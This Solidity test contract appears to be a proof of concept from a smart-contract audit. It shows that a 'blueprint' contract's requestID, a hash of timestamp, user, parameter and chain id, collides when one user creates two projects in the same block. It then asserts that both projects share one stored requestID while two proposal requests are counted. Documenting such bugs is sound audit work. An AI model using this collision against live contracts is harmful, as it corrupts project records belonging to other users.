// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L07_r2 is ExhibitHarness {
    address internal attacker;

    function _setup() private {
        attacker = address(0xB0B);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setup();

        bytes32 pid1 = bytes32(uint256(0x1111));
        bytes32 pid2 = bytes32(uint256(0x2222));
        string memory recParam = "eyJ0eXBlIjoiREEifQ==";

        // Two distinct projects, same user, same base64RecParam, same block.timestamp.
        // requestID = keccak256(timestamp, userAddress, base64RecParam, chainid) -- projectId
        // and serverURL are NOT part of the salt, so the two requestIDs collide.
        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, recParam, "https://a.example");
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, recParam, "https://b.example");
        vm.stopPrank();

        assertEq(req1, req2, "requestIDs did not collide");

        (, bytes32 stored1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(pid2);
        assertEq(stored1, stored2, "projects do not share the colliding requestID");
        assertEq(stored1, req1, "stored requestID mismatch");

        // Two distinct proposal requests were counted but only one unique requestID exists.
        assertEq(blueprint.totalProposalRequest(), 2, "totalProposalRequest mismatch");
    }
}
